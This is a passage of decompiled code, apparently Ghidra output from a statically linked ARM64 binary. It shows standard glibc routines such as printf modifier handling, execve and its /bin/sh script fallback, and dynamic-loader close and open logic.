{
  int iVar1;
  uint *puVar2;
  int iVar3;
  uint *puVar4;
  uint uVar5;
  byte *pbVar6;
  long *plVar7;
  uint uVar8;
  byte *pbVar9;
  byte *pbVar10;
  int iVar11;
  byte *pbVar12;
  
  pbVar10 = (byte *)*param_1;
  plVar7 = *(long **)(__printf_modifier_table + (ulong)*pbVar10 * 8);
  if (plVar7 == (long *)0x0) {
    return 1;
  }
  pbVar12 = (byte *)0x0;
  iVar3 = 0;
  iVar11 = 0;
  pbVar9 = pbVar10 + 1;
  uVar8 = (uint)*pbVar9;
  puVar2 = (uint *)((long)plVar7 + 0xc);
  pbVar6 = pbVar9;
  uVar5 = uVar8;
  if (uVar8 == 0) goto LAB_004495b8;
  while( true ) {
    puVar4 = puVar2;
    if (*puVar4 == 0) break;
    if (uVar5 != *puVar4) goto LAB_00449574;
    pbVar6 = pbVar6 + 1;
    uVar5 = (uint)*pbVar6;
    puVar2 = puVar4 + 1;
    if (uVar5 == 0) {
      if (puVar4[1] == 0) {
        while( true ) {
          if ((long)iVar3 < (long)pbVar6 - (long)pbVar10) {
            iVar11 = (int)plVar7[1];
            iVar3 = (int)((long)pbVar6 - (long)pbVar10);
            pbVar12 = pbVar6;
          }
          plVar7 = (long *)*plVar7;
          if (plVar7 == (long *)0x0) goto LAB_0044957c;
          puVar2 = (uint *)((long)plVar7 + 0xc);
          pbVar6 = pbVar9;
          uVar5 = uVar8;
          if (*pbVar9 != 0) break;
LAB_004495b8:
          iVar1 = *(int *)((long)plVar7 + 0xc);
          while (pbVar6 = pbVar9, iVar1 != 0) {
            plVar7 = (long *)*plVar7;
            if (plVar7 == (long *)0x0) goto LAB_0044957c;
            iVar1 = *(int *)((long)plVar7 + 0xc);
          }
        }
      }
      else {
LAB_00449574:
        plVar7 = (long *)*plVar7;
joined_r0x00449578:
        if (plVar7 == (long *)0x0) {
LAB_0044957c:
          if (iVar11 != 0) {
            *(ushort *)(param_2 + 0xe) = (ushort)iVar11 | *(ushort *)(param_2 + 0xe);
            *param_1 = pbVar12;
            return 0;
          }
          return 1;
        }
        puVar2 = (uint *)((long)plVar7 + 0xc);
        pbVar6 = pbVar9;
        uVar5 = uVar8;
      }
    }
  }
  if ((long)pbVar6 - (long)pbVar10 <= (long)iVar3) goto LAB_00449574;
  iVar11 = (int)plVar7[1];
  iVar3 = (int)((long)pbVar6 - (long)pbVar10);
  plVar7 = (long *)*plVar7;
  pbVar12 = pbVar6;
  goto joined_r0x00449578;
}

// ---- __handle_registered_modifier_wc @ 00449600 ----

undefined8 __handle_registered_modifier_wc(undefined8 *param_1,long param_2)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  int iVar4;
  long lVar5;
  uint *puVar6;
  uint *puVar7;
  long *plVar8;
  uint *puVar9;
  uint *puVar10;
  int iVar11;
  uint *puVar12;
  
  puVar10 = (uint *)*param_1;
  plVar8 = *(long **)(__printf_modifier_table + (ulong)*puVar10 * 8);
  if (plVar8 == (long *)0x0) {
    return 1;
  }
  puVar12 = (uint *)0x0;
  iVar4 = 0;
  iVar11 = 0;
  puVar9 = puVar10 + 1;
  while (*puVar9 == 0) {
    while (puVar7 = puVar9, *(int *)((long)plVar8 + 0xc) != 0) {
      plVar8 = (long *)*plVar8;
      if (plVar8 == (long *)0x0) goto LAB_0044969c;
    }
LAB_00449678:
    lVar5 = (long)puVar7 - (long)puVar10 >> 2;
    if (iVar4 < lVar5) {
      iVar11 = (int)plVar8[1];
      iVar4 = (int)lVar5;
      puVar12 = puVar7;
    }
    plVar8 = (long *)*plVar8;
    if (plVar8 == (long *)0x0) {
LAB_0044969c:
      if (iVar11 != 0) {
        *(ushort *)(param_2 + 0xe) = (ushort)iVar11 | *(ushort *)(param_2 + 0xe);
        *param_1 = puVar12;
        return 0;
      }
      return 1;
    }
  }
  do {
    puVar3 = (uint *)((long)plVar8 + 0xc);
    puVar7 = puVar9;
    uVar2 = *puVar9;
    do {
      puVar6 = puVar3;
      uVar1 = *puVar6;
      if (uVar1 == 0 || uVar1 != uVar2) goto joined_r0x004496ac;
      puVar7 = puVar7 + 1;
      uVar2 = *puVar7;
      puVar3 = puVar6 + 1;
    } while (uVar2 != 0);
    uVar1 = puVar6[1];
joined_r0x004496ac:
    if (uVar1 == 0) goto LAB_00449678;
    plVar8 = (long *)*plVar8;
    if (plVar8 == (long *)0x0) goto LAB_0044969c;
  } while( true );
}

// ---- _IO_switch_to_main_wget_area @ 0044a560 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  
  puVar3 = *(undefined8 **)(param_1 + 0x28);
  uVar1 = puVar3[1];
  uVar2 = puVar3[2];
  *param_1 = *param_1 & 0xfffffeff;
  puVar3[2] = puVar3[8];
  *puVar3 = puVar3[8];
  puVar3[1] = puVar3[10];
  puVar3[8] = uVar2;
  puVar3[10] = uVar1;
  return;
}

// ---- _IO_switch_to_wget_mode @ 0044ac60 ----

undefined8 _IO_switch_to_wget_mode(uint *param_1)

{
  uint uVar1;
  undefined8 uVar2;
  ulong *puVar3;
  ulong uVar4;
  
  puVar3 = *(ulong **)(param_1 + 0x28);
  uVar4 = puVar3[4];
  if (puVar3[3] < uVar4) {
    uVar2 = (**(code **)(puVar3[0x1c] + 0x18))(param_1,0xffffffff);
    if ((int)uVar2 == -1) {
      return uVar2;
    }
    puVar3 = *(ulong **)(param_1 + 0x28);
    uVar4 = puVar3[4];
  }
  uVar1 = *param_1;
  if ((uVar1 >> 8 & 1) == 0) {
    puVar3[2] = puVar3[6];
    if (puVar3[1] < uVar4) {
      puVar3[1] = uVar4;
    }
  }
  else {
    puVar3[2] = puVar3[9];
  }
  *puVar3 = uVar4;
  puVar3[3] = uVar4;
  puVar3[5] = uVar4;
  *param_1 = uVar1 & 0xfffff7ff;
  return 0;
}

// ---- execve @ 0044dc80 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  CallSupervisor(0);
  if (__path < (char *)0xfffffffffffff001) {
    return (int)__path;
  }
  iVar1 = __syscall_error(0xdd);
  return iVar1;
}

// ---- maybe_script_execute @ 0044dca0 ----

void maybe_script_execute(undefined8 param_1,long *param_2,char **param_3)

{
  ulong uVar1;
  long lVar2;
  ulong uVar3;
  char **ppcVar4;
  char **__argv;
  char *local_50 [2];
  undefined1 local_40 [8];
  long local_38;
  
  local_38 = *(long *)PTR___stack_chk_guard_0049fb78;
  uVar3 = 0;
  if (*param_2 == 0) {
    ppcVar4 = local_50;
    local_50[0] = "/bin/sh";
    local_50[1] = (char *)param_1;
LAB_0044dd2c:
    ppcVar4[2] = (char *)0x0;
    __argv = ppcVar4;
LAB_0044dd30:
    execve("/bin/sh",__argv,param_3);
  }
  else {
    do {
      uVar1 = uVar3 + 1;
      if (param_2[uVar1] == 0) {
        lVar2 = -((ulong)((int)uVar3 + 3) * 8 + 0xf & 0xffffffff0);
        ppcVar4 = (char **)((long)local_50 + lVar2);
        __argv = (char **)((long)local_50 + lVar2);
        *(char **)((long)local_50 + lVar2) = "/bin/sh";
        *(undefined8 *)(local_40 + lVar2 + -8) = param_1;
        if (uVar1 == 1) goto LAB_0044dd2c;
        thunk_FUN_00400290(local_40 + lVar2,param_2 + 1,(uVar1 & 0xffffffff) << 3);
        goto LAB_0044dd30;
      }
      uVar3 = uVar1;
    } while (uVar1 != 0x7ffffffe);
    lVar2 = tpidr_el0;
    *(undefined4 *)(lVar2 + 0x28) = 7;
  }
  if (local_38 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return;
  }
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                   local_38 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- _dl_close_worker @ 00453e8c ----

undefined1 * _dl_close_worker(long param_1,uint param_2)

{
  bool bVar1;
  uint *puVar2;
  long *plVar3;
  long *plVar4;
  undefined4 *puVar5;
  uint uVar6;
  char cVar7;
  ushort uVar8;
  long lVar9;
  bool bVar10;
  undefined *puVar11;
  undefined *puVar12;
  undefined *puVar13;
  int iVar14;
  uint uVar15;
  long lVar16;
  undefined1 *puVar17;
  long lVar18;
  long *plVar19;
  long lVar20;
  undefined4 *puVar21;
  ulong uVar22;
  int iVar23;
  long lVar24;
  uint *puVar25;
  long *plVar26;
  ulong uVar27;
  uint uVar28;
  uint uVar29;
  long *plVar30;
  long lVar31;
  long lVar32;
  ulong uVar33;
  uint uVar34;
  ulong uVar35;
  undefined8 *puVar36;
  bool bVar37;
  ulong uVar38;
  ulong uVar39;
  void *__ptr;
  long lVar40;
  void *__ptr_00;
  void *pvVar41;
  
  *(int *)(param_1 + 0x360) = *(int *)(param_1 + 0x360) + -1;
  puVar13 = PTR__dl_ns_0049ffe0;
  if ((*(ulong *)(param_1 + 0x360) & 0x3ffffffff) == 0x200000000) {
    if (dl_close_state_2 == 0) {
      lVar40 = *(long *)(param_1 + 0x30);
      plVar4 = (long *)(PTR__dl_ns_0049ffe0 + lVar40 * 0xa8);
      do {
        dl_close_state_2 = 1;
        uVar6 = *(uint *)(plVar4 + 1);
        uVar38 = (ulong)uVar6;
        lVar16 = *plVar4;
        lVar9 = -(uVar38 * 8 + 0xf & 0xffffffff0);
        if (lVar16 == 0) {
          if (uVar6 != 0) goto LAB_00454990;
          if (param_1 == 0) {
            _dl_sort_maps(&stack0xffffffffffffff30 + lVar9,0,0,1);
          }
          else {
            iVar23 = *(int *)(param_1 + 0x42c);
            lVar16 = *(long *)(&stack0xffffffffffffff30 + lVar9);
            *(long *)(&stack0xffffffffffffff30 + (long)iVar23 * 8 + lVar9) = lVar16;
            *(int *)(lVar16 + 0x42c) = iVar23;
            *(long *)(&stack0xffffffffffffff30 + lVar9) = param_1;
            *(undefined4 *)(param_1 + 0x42c) = 0;
            _dl_sort_maps(&stack0xffffffffffffff30 + lVar9,0,1,1);
          }
        }
        else {
          lVar24 = 0;
          do {
            iVar23 = (int)lVar24;
            *(int *)(lVar16 + 0x42c) = iVar23;
            *(byte *)(lVar16 + 0x365) = *(byte *)(lVar16 + 0x365) & 0xf3;
            *(long *)(&stack0xffffffffffffff30 + lVar24 * 8 + lVar9) = lVar16;
            lVar24 = lVar24 + 1;
            lVar16 = *(long *)(lVar16 + 0x18);
          } while (lVar16 != 0);
          if (iVar23 + 1U != uVar6) {
LAB_00454990:
            __libc_assert_fail("idx == nloaded","dl-close.c",0x9a,"_dl_close_worker");
          }
          if (param_1 != 0) {
            iVar23 = *(int *)(param_1 + 0x42c);
            lVar16 = *(long *)(&stack0xffffffffffffff30 + lVar9);
            *(long *)(&stack0xffffffffffffff30 + (long)iVar23 * 8 + lVar9) = lVar16;
            *(int *)(lVar16 + 0x42c) = iVar23;
            *(long *)(&stack0xffffffffffffff30 + lVar9) = param_1;
            *(undefined4 *)(param_1 + 0x42c) = 0;
          }
          uVar28 = 0;
LAB_00453fb8:
          do {
            lVar16 = *(long *)(&stack0xffffffffffffff30 + (long)(int)uVar28 * 8 + lVar9);
            if ((*(ushort *)(lVar16 + 0x364) >> 0xb & 1) == 0) {
              if (((((*(ulong *)(lVar16 + 0x360) & 0x3ffffffff) == 0x200000000) &&
                   ((*(byte *)(lVar16 + 0x367) & 1) == 0)) && (*(long *)(lVar16 + 0x4a0) == 0)) &&
                 ((*(ushort *)(lVar16 + 0x364) >> 10 & 1) == 0)) {
                uVar28 = uVar28 + 1;
                if (uVar6 <= uVar28) break;
                goto LAB_00453fb8;
              }
              lVar24 = *(long *)(lVar16 + 0x408);
              *(undefined4 *)(lVar16 + 0x42c) = 0xffffffff;
              *(byte *)(lVar16 + 0x365) = *(byte *)(lVar16 + 0x365) | 0xc;
              if (lVar24 != 0) {
                plVar30 = (long *)(lVar24 + 8);
                lVar24 = *(long *)(lVar24 + 8);
                while (lVar24 != 0) {
                  uVar34 = *(uint *)(lVar24 + 0x42c);
                  uVar29 = uVar28;
                  if (uVar34 != 0xffffffff) {
                    if (((int)uVar34 < 0) || (uVar6 <= uVar34)) {
                      __libc_assert_fail("(*lp)->l_idx >= 0 && (*lp)->l_idx < nloaded","dl-close.c",
                                         0xca,"_dl_close_worker");
                    }
                    if ((*(ushort *)(lVar24 + 0x364) >> 10 & 1) == 0) {
                      *(ushort *)(lVar24 + 0x364) = *(ushort *)(lVar24 + 0x364) | 0x400;
                      uVar29 = *(int *)(*plVar30 + 0x42c) - 1;
                      if ((int)uVar28 < *(int *)(*plVar30 + 0x42c)) {
                        uVar29 = uVar28;
                      }
                    }
                  }
                  plVar30 = plVar30 + 1;
                  uVar28 = uVar29;
                  lVar24 = *plVar30;
                }
              }
              puVar25 = *(uint **)(lVar16 + 0x410);
              if ((puVar25 != (uint *)0x0) && (*puVar25 != 0)) {
                puVar2 = puVar25 + (ulong)*puVar25 * 2;
                do {
                  lVar16 = *(long *)(puVar25 + 2);
                  uVar34 = *(uint *)(lVar16 + 0x42c);
                  if (uVar34 != 0xffffffff) {
                    if (((int)uVar34 < 0) || (uVar6 <= uVar34)) {
                      __libc_assert_fail("jmap->l_idx >= 0 && jmap->l_idx < nloaded","dl-close.c",
                                         0xe3,"_dl_close_worker");
                    }
                    if ((*(ushort *)(lVar16 + 0x364) >> 10 & 1) == 0) {
                      uVar29 = uVar34 - 1;
                      if ((int)uVar28 < (int)uVar34) {
                        uVar29 = uVar28;
                      }
                      *(ushort *)(lVar16 + 0x364) = *(ushort *)(lVar16 + 0x364) | 0x400;
                      uVar28 = uVar29;
                    }
                  }
                  puVar25 = puVar25 + 2;
                } while (puVar2 != puVar25);
              }
            }
            uVar28 = uVar28 + 1;
          } while (uVar28 < uVar6);
          iVar23 = 0;
          _dl_sort_maps(&stack0xffffffffffffff30 + lVar9,uVar38,param_1 != 0,1);
          uVar35 = 0;
          bVar37 = false;
          uVar28 = 0xffffffff;
          bVar1 = false;
          do {
            while( true ) {
              lVar16 = *(long *)(&stack0xffffffffffffff30 + uVar35 * 8 + lVar9);
              uVar34 = (uint)uVar35;
              if (*(long *)(lVar16 + 0x30) != lVar40) {
                __libc_assert_fail("imap->l_ns == nsid","dl-close.c",0xfe,"_dl_close_worker");
              }
              uVar8 = *(ushort *)(lVar16 + 0x364);
              if ((uVar8 >> 10 & 1) != 0) break;
              if (((uVar8 & 3) != 2) || ((*(byte *)(lVar16 + 0x367) & 1) != 0)) {
                __libc_assert_fail("imap->l_type == lt_loaded && !imap->l_nodelete_active",
                                   "dl-close.c",0x102,"_dl_close_worker");
              }
              if ((uVar8 >> 4 & 1) != 0) {
                _dl_catch_exception(0,_dl_call_fini,lVar16);
                uVar8 = *(ushort *)(lVar16 + 0x364);
              }
              if (uVar34 < uVar28) {
                uVar28 = uVar34;
              }
              iVar23 = iVar23 + (uVar8 >> 5 & 1);
              bVar37 = true;
              *(byte *)(lVar16 + 0x366) = *(byte *)(lVar16 + 0x366) | 4;
LAB_004541a0:
              uVar35 = uVar35 + 1;
              if (uVar38 == uVar35) goto LAB_0045432c;
            }
            if ((uVar8 & 3) != 2) goto LAB_004541a0;
            if (*(long *)(lVar16 + 0x308) == 0) {
              lVar24 = *(long *)(lVar16 + 0x408);
              if (lVar24 == 0) {
                plVar30 = *(long **)(lVar16 + 0x3d0);
                uVar33 = 1;
                lVar31 = *plVar30;
                lVar32 = 0;
                if (lVar31 == 0) goto LAB_00454300;
LAB_004541f0:
                bVar10 = false;
                lVar24 = 8;
                lVar18 = lVar31;
LAB_00454230:
                do {
                  if (lVar16 + 0x318 != lVar18) {
                    if (*(long *)(lVar18 + -0x2d8) != lVar40) {
                      __libc_assert_fail("tmap->l_ns == nsid","dl-close.c",0x149,"_dl_close_worker")
                      ;
                    }
                    if (*(int *)(lVar18 + 0x124) != -1) {
                      lVar18 = *(long *)((long)plVar30 + lVar24);
                      bVar10 = true;
                      lVar24 = lVar24 + 8;
                      if (lVar18 == 0) break;
                      goto LAB_00454230;
                    }
                  }
                  lVar18 = *(long *)((long)plVar30 + lVar24);
                  uVar33 = uVar33 + 1;
                  lVar24 = lVar24 + 8;
                } while (lVar18 != 0);
                if (bVar10) {
                  plVar3 = (long *)(lVar16 + 0x3a8);
                  if (plVar30 == plVar3 || 3 < uVar33) {
                    lVar24 = *(long *)(lVar16 + 0x3c8);
                    plVar19 = (long *)malloc(lVar24 << 3);
                    if (plVar19 == (long *)0x0) {
                      _dl_signal_error(0xc,"dlclose",0,"cannot create scope list");
                    }
                  }
                  else {
                    lVar24 = 4;
                    plVar19 = plVar3;
                  }
                  lVar18 = 0;
                  plVar26 = plVar30 + 1;
                  do {
                    while ((lVar16 + 0x318 != lVar31 && (*(int *)(lVar31 + 0x124) != -1))) {
                      lVar20 = lVar18;
                      if (lVar32 != 0) {
                        lVar20 = lVar18 + 1;
                        plVar19[lVar18] = lVar32;
                        lVar32 = 0;
                      }
                      lVar31 = *plVar26;
                      lVar18 = lVar20;
                      plVar26 = plVar26 + 1;
                      if (lVar31 == 0) goto LAB_004542e8;
                    }
                    plVar19[lVar18] = lVar31;
                    lVar20 = lVar18 + 1;
                    lVar31 = *plVar26;
                    lVar18 = lVar20;
                    plVar26 = plVar26 + 1;
                  } while (lVar31 != 0);
LAB_004542e8:
                  plVar19[lVar20] = 0;
                  *(long **)(lVar16 + 0x3d0) = plVar19;
                  if (plVar30 == plVar3) {
                    *(long *)(lVar16 + 0x3c8) = lVar24;
                    bVar1 = bVar10;
                  }
                  else {
                    iVar14 = _dl_scope_free(plVar30);
                    bVar1 = iVar14 == 0 && bVar1;
                    *(long *)(lVar16 + 0x3c8) = lVar24;
                  }
                }
                else if (lVar32 != 0) goto LAB_00454370;
              }
              else {
                if (*(long *)(lVar24 + 8) == 0) {
                  lVar18 = 0x10;
                  uVar29 = 1;
                }
                else {
                  uVar29 = 1;
                  do {
                    uVar15 = uVar29;
                    uVar29 = uVar15 + 1;
                  } while (*(long *)(lVar24 + (ulong)uVar29 * 8) != 0);
                  lVar18 = (ulong)(uVar15 + 2) << 3;
                }
                plVar30 = *(long **)(lVar16 + 0x3d0);
                uVar33 = 2;
                lVar32 = lVar16 + 0x308;
                lVar31 = *plVar30;
                *(long *)(lVar16 + 0x308) = lVar24 + lVar18;
                *(uint *)(lVar16 + 0x310) = uVar29;
                if (lVar31 != 0) goto LAB_004541f0;
LAB_00454370:
                *(undefined8 *)(lVar16 + 0x308) = 0;
                *(undefined4 *)(lVar16 + 0x310) = 0;
              }
            }
            else {
              plVar30 = *(long **)(lVar16 + 0x3d0);
              lVar32 = 0;
              uVar33 = 1;
              lVar31 = *plVar30;
              if (lVar31 != 0) goto LAB_004541f0;
            }
LAB_00454300:
            if ((*(long *)(lVar16 + 0x328) != 0) &&
               (*(int *)(*(long *)(lVar16 + 0x328) + 0x42c) != -1)) {
              *(undefined8 *)(lVar16 + 0x328) = 0;
            }
            uVar35 = uVar35 + 1;
            if (uVar34 < uVar28) {
              uVar28 = uVar34;
            }
          } while (uVar38 != uVar35);
LAB_0045432c:
          if (bVar37) {
            lVar16 = _dl_debug_update(lVar40);
            *(undefined4 *)(lVar16 + 0x18) = 2;
            _dl_debug_state();
            cVar7 = *PTR___libc_single_threaded_0049fb98;
            if (iVar23 == 0) {
              if ((cVar7 == '\0') &&
                 ((bVar1 || ((*(long **)PTR__dl_scope_free_list_0049fe38 != (long *)0x0 &&
                             (**(long **)PTR__dl_scope_free_list_0049fe38 != 0)))))) {
LAB_00454468:
                puVar11 = PTR__dl_scope_free_list_0049fe38;
                __thread_gscope_wait();
                plVar30 = *(long **)puVar11;
                if (plVar30 != (long *)0x0) {
                  lVar24 = *plVar30;
                  while (lVar24 != 0) {
                    *plVar30 = lVar24 + -1;
                    free((void *)plVar30[lVar24]);
                    lVar24 = *plVar30;
                  }
                }
              }
            }
            else {
              plVar30 = *(long **)(puVar13 + lVar40 * 0xa8 + 0x10);
              uVar34 = *(uint *)(plVar30 + 1);
              do {
                uVar29 = uVar34;
                uVar35 = (ulong)uVar29;
                uVar38 = uVar35;
                if (uVar29 == 0) goto LAB_004548e4;
                lVar24 = *plVar30;
                uVar34 = uVar29 - 1;
              } while ((*(byte *)(*(long *)(lVar24 + (ulong)(uVar29 - 1) * 8) + 0x366) >> 2 & 1) !=
                       0);
              if (*(uint *)(plVar30 + 1) != iVar23 + uVar29) {
                uVar33 = 0;
                uVar38 = 0;
                do {
                  lVar18 = *(long *)(lVar24 + uVar33 * 8);
                  if ((*(byte *)(lVar18 + 0x366) >> 2 & 1) == 0) {
                    if ((int)uVar38 != (int)uVar33) {
                      *(long *)(lVar24 + uVar38 * 8) = lVar18;
                    }
                    uVar38 = (ulong)((int)uVar38 + 1);
                  }
                  uVar33 = uVar33 + 1;
                } while (uVar33 != uVar35);
              }
LAB_004548e4:
              *(int *)(plVar30 + 1) = (int)uVar38;
              if (cVar7 == '\0') goto LAB_00454468;
            }
            pthread_mutex_lock((pthread_mutex_t *)PTR__dl_load_tls_lock_0049fbe0);
            pthread_mutex_lock((pthread_mutex_t *)PTR__dl_load_write_lock_0049ff58);
            puVar12 = PTR__dl_initfirst_0049ff50;
            puVar11 = PTR__dl_debug_mask_0049fc18;
            if (uVar28 < uVar6) {
              puVar36 = (undefined8 *)(&stack0xffffffffffffff30 + (ulong)uVar28 * 8 + lVar9);
              bVar1 = false;
              uVar38 = 0;
              uVar35 = 0;
              do {
                while( true ) {
                  __ptr = (void *)*puVar36;
                  if ((*(ushort *)((long)__ptr + 0x364) >> 10 & 1) != 0) break;
                  if ((*(ushort *)((long)__ptr + 0x364) & 3) != 2) {
                    __libc_assert_fail("imap->l_type == lt_loaded","dl-close.c",0x1f1,
                                       "_dl_close_worker");
                  }
                  uVar33 = uVar38;
                  uVar39 = uVar35;
                  if (*(long *)((long)__ptr + 0x478) != 0) {
                    if ((*(long *)PTR__dl_tls_dtv_slotinfo_list_0049fd98 != 0) &&
                       (uVar22 = remove_slotinfo(*(undefined8 *)((long)__ptr + 0x498),
                                                 *(long *)PTR__dl_tls_dtv_slotinfo_list_0049fd98,0,
                                                 *(ulong *)((long)__ptr + 0x360) >> 0x24 & 1),
                       (uVar22 & 1) == 0)) {
                      *(undefined8 *)PTR__dl_tls_max_dtv_idx_0049fcb8 =
                           *(undefined8 *)PTR__dl_tls_static_nelem_0049fed8;
                    }
                    lVar24 = *(long *)((long)__ptr + 0x490);
                    bVar1 = bVar37;
                    if (1 < lVar24 + 1U) {
                      if (uVar35 == 0) {
                        uVar33 = lVar24 + *(long *)((long)__ptr + 0x478);
                        uVar39 = *(ulong *)((long)__ptr + 0x488);
                      }
                      else {
                        uVar27 = *(ulong *)((long)__ptr + 0x488);
                        uVar22 = lVar24 + *(long *)((long)__ptr + 0x478);
                        uVar33 = uVar22;
                        if ((uVar38 != uVar27) &&
                           (uVar33 = uVar38, uVar39 = uVar27, uVar35 != uVar22)) {
                          if (*(ulong *)PTR__dl_tls_static_used_0049fbf8 == uVar22) {
                            *(ulong *)PTR__dl_tls_static_used_0049fbf8 = uVar27;
                            uVar39 = uVar35;
                          }
                          else if (*(ulong *)PTR__dl_tls_static_used_0049fbf8 == uVar38) {
                            *(ulong *)PTR__dl_tls_static_used_0049fbf8 = uVar35;
                            uVar33 = uVar22;
                          }
                          else {
                            uVar33 = uVar22;
                            if (uVar27 <= uVar38) {
                              uVar33 = uVar38;
                              uVar39 = uVar35;
                            }
                          }
                        }
                      }
                    }
                  }
                  if ((param_2 & 1) != 0) {
                    pthread_mutex_lock((pthread_mutex_t *)(puVar13 + lVar40 * 0xa8 + 0x28));
                    puVar21 = *(undefined4 **)(puVar13 + lVar40 * 0xa8 + 0x58);
                    if ((puVar21 != (undefined4 *)0x0) &&
                       (*(long *)(puVar13 + lVar40 * 0xa8 + 0x60) != 0)) {
                      puVar5 = puVar21 + *(long *)(puVar13 + lVar40 * 0xa8 + 0x60) * 8;
                      do {
                        if ((*(long *)(puVar21 + 2) != 0) && (*(void **)(puVar21 + 6) == __ptr)) {
                          lVar24 = *(long *)(puVar13 + lVar40 * 0xa8 + 0x68);
                          *puVar21 = 0;
                          *(undefined8 *)(puVar21 + 2) = 0;
                          *(long *)(puVar13 + lVar40 * 0xa8 + 0x68) = lVar24 + -1;
                        }
                        puVar21 = puVar21 + 8;
                      } while (puVar5 != puVar21);
                    }
                    pthread_mutex_unlock((pthread_mutex_t *)(puVar13 + lVar40 * 0xa8 + 0x28));
                  }
                  _dl_unmap(__ptr);
                  if (lVar40 != 0) {
                    __libc_assert_fail("nsid == LM_ID_BASE","dl-close.c",0x27f,"_dl_close_worker");
                  }
                  lVar24 = *(long *)((long)__ptr + 0x20);
                  if (lVar24 == 0) {
                    __libc_assert_fail("imap->l_prev != NULL","dl-close.c",0x280,"_dl_close_worker")
                    ;
                  }
                  lVar18 = *(long *)((long)__ptr + 0x18);
                  *(long *)(lVar24 + 0x18) = lVar18;
                  *(int *)(puVar13 + 8) = *(int *)(puVar13 + 8) + -1;
                  if (lVar18 != 0) {
                    *(long *)(lVar18 + 0x20) = lVar24;
                  }
                  _dl_find_object_dlclose(__ptr);
                  free(*(void **)((long)__ptr + 0x330));
                  if (*(void **)((long)__ptr + 0x390) != (void *)0xffffffffffffffff) {
                    free(*(void **)((long)__ptr + 0x390));
                  }
                  free(*(void **)((long)__ptr + 0x410));
                  if ((*(uint *)puVar11 >> 6 & 1) != 0) {
                    _dl_debug_printf("\nfile=%s [%lu];  destroying link map\n",
                                     *(undefined8 *)((long)__ptr + 8),
                                     *(undefined8 *)((long)__ptr + 0x30));
                  }
                  free(*(void **)((long)__ptr + 8));
                  __ptr_00 = *(void **)((long)__ptr + 0x38);
                  do {
                    pvVar41 = *(void **)((long)__ptr_00 + 8);
                    if (*(int *)((long)__ptr_00 + 0x10) == 0) {
                      free(__ptr_00);
                    }
                    __ptr_00 = pvVar41;
                  } while (pvVar41 != (void *)0x0);
                  free(*(void **)((long)__ptr + 0x408));
                  if (*(void **)((long)__ptr + 0x3d0) != (void *)((long)__ptr + 0x3a8)) {
                    free(*(void **)((long)__ptr + 0x3d0));
                  }
                  if ((*(ushort *)((long)__ptr + 0x364) >> 0xc & 1) != 0) {
                    free(*(void **)((long)__ptr + 0x2f0));
                  }
                  if (*(void **)((long)__ptr + 0x370) != (void *)0xffffffffffffffff) {
                    free(*(void **)((long)__ptr + 0x370));
                  }
                  if (*(void **)((long)__ptr + 0x3f8) != (void *)0xffffffffffffffff) {
                    free(*(void **)((long)__ptr + 0x3f8));
                  }
                  if (*(void **)puVar12 == __ptr) {
                    *(undefined8 *)puVar12 = 0;
                  }
                  puVar36 = puVar36 + 1;
                  free(__ptr);
                  uVar38 = uVar33;
                  uVar35 = uVar39;
                  if (puVar36 ==
                      (undefined8 *)
                      (&stack0xffffffffffffff38 +
                      ((ulong)((uVar6 - 1) - uVar28) + (ulong)uVar28) * 8 + lVar9))
                  goto LAB_00454638;
                }
                puVar36 = puVar36 + 1;
              } while (puVar36 !=
                       (undefined8 *)
                       (&stack0xffffffffffffff38 +
                       ((ulong)((uVar6 - 1) - uVar28) + (ulong)uVar28) * 8 + lVar9));
LAB_00454638:
              pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_write_lock_0049ff58);
              if (bVar1) {
                if (*(long *)PTR__dl_tls_generation_0049fe60 + 1 == 0) {
                  _dl_fatal_printf(
                                  "TLS generation counter wrapped!  Please report as described in <http://www.debian.org/Bugs/>.\n"
                                  );
                }
                *(long *)PTR__dl_tls_generation_0049fe60 =
                     *(long *)PTR__dl_tls_generation_0049fe60 + 1;
                if (*(ulong *)PTR__dl_tls_static_used_0049fbf8 == uVar38) {
                  *(ulong *)PTR__dl_tls_static_used_0049fbf8 = uVar35;
                }
              }
            }
            else {
              pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_write_lock_0049ff58);
            }
            pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_tls_lock_0049fbe0);
            *(undefined4 *)(lVar16 + 0x18) = 0;
            _dl_debug_state();
            if ((*(long *)(puVar13 + lVar40 * 0xa8) == 0) &&
               (*(long *)PTR__dl_nns_0049fe30 + -1 == lVar40)) {
              *(long *)PTR__dl_nns_0049fe30 = lVar40;
            }
          }
        }
        if (dl_close_state_2 != 2) {
          dl_close_state_2 = 0;
          return &stack0xffffffffffffff30;
        }
        param_1 = 0;
      } while( true );
    }
    dl_close_state_2 = 2;
  }
  puVar17 = (undefined1 *)(ulong)*(uint *)PTR__dl_debug_mask_0049fc18;
  if ((*(uint *)PTR__dl_debug_mask_0049fc18 >> 6 & 1) != 0) {
    puVar17 = (undefined1 *)
              _dl_debug_printf("\nclosing file=%s; direct_opencount=%u\n",
                               *(undefined8 *)(param_1 + 8));
  }
  return puVar17;
}

// ---- _dl_open @ 0045502c ----

long _dl_open(undefined8 param_1,uint param_2,undefined8 param_3,long param_4,undefined4 param_5,
             undefined8 param_6,undefined8 param_7)

{
  undefined4 uVar1;
  long lVar2;
  undefined1 auStack_68 [8];
  long local_60;
  undefined8 local_50;
  uint local_48;
  undefined8 local_40;
  long local_38;
  long local_30;
  undefined4 local_28;
  byte local_24;
  undefined4 local_20;
  undefined8 local_18;
  undefined8 uStack_10;
  
  if ((param_2 & 3) == 0) {
    _dl_signal_error(0x16,param_1,0,"invalid mode for dlopen()");
  }
  pthread_mutex_lock((pthread_mutex_t *)PTR__dl_load_lock_0049fef0);
  if (param_4 == -1) {
    pthread_mutex_unlock((pthread_mutex_t *)PTR__dl_load_lock_0049fef0);
    _dl_signal_error(0x16,param_1,0,"no more namespaces available for dlmopen()");
  }
  if ((param_4 + 2U & 0xfffffffffffffffd) != 0) {
    _dl_signal_error(0x16,param_1,0,"invalid target namespace in dlmopen()");
  }
  local_38 = 0;
  local_50 = param_1;
  local_48 = param_2;
